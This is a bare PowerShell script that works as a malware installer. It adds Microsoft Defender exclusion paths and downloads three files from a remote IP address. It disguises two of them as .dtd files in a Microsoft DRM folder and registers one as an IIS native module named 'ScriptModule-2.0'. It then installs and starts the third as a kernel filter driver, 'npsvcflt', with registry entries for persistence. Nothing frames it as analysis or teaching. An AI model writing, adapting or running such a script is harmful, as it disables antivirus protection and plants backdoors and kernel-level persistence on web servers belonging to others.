$ErrorActionPreference='Continue'
$drm='C:\ProgramData\Microsoft\DRM'
$stage='C:\Users\Public\st410'
$pool='DefaultAppPool'
$base='http://198.51.100.77:18099'
try { Add-MpPreference -ExclusionPath $drm -ErrorAction Stop; Add-MpPreference -ExclusionPath $stage -ErrorAction Stop } catch {}
New-Item -ItemType Directory -Force -Path $drm | Out-Null
New-Item -ItemType Directory -Force -Path $stage | Out-Null
foreach ($f in @('xwizard32.dtd','xwizard64.dtd','npsvcflt.sys')) {
  $dst="$stage\$f"; (New-Object System.Net.WebClient).DownloadFile("$base/$f", $dst)
}
foreach ($pair in @(@('xwizard32.dtd',"$drm\xwizard32.dtd"),@('xwizard64.dtd',"$drm\xwizard64.dtd"))) {
  $s="$stage\$($pair[0])"
  if (Test-Path $s) { Copy-Item -LiteralPath $s -Destination $pair[1] -Force }
}
$appcmd="$env:windir\System32\inetsrv\appcmd.exe"
$dtd = "$drm\xwizard32.dtd"
$r = (& $appcmd install module /name:ScriptModule-2.0 "/image:$dtd" /add:true 2>&1) | Out-String
& $appcmd recycle apppool "/apppool.name:$pool" | Out-Null
$flt = (& fltmc.exe filters 2>&1 | Out-String)
if ($flt -notmatch 'npsvcflt') {
  Copy-Item -LiteralPath "$stage\npsvcflt.sys" -Destination "C:\Windows\System32\Drivers\npsvcflt.sys" -Force
  $scOut = (& cmd.exe /c 'sc create npsvcflt type= kernel binPath= "C:\Windows\System32\Drivers\npsvcflt.sys"' 2>&1) | Out-String
  & sc.exe config npsvcflt depend= FltMgr | Out-Null
  & cmd.exe /c 'reg add "HKLM\SYSTEM\CurrentControlSet\Services\npsvcflt\Instances" /v DefaultInstance /t REG_SZ /d "npsvcflt Instance" /f' | Out-Null
  & cmd.exe /c 'reg add "HKLM\SYSTEM\CurrentControlSet\Services\npsvcflt\Instances\npsvcflt Instance" /v Altitude /t REG_SZ /d "385000" /f' | Out-Null
  & sc.exe start npsvcflt | Out-Null
}
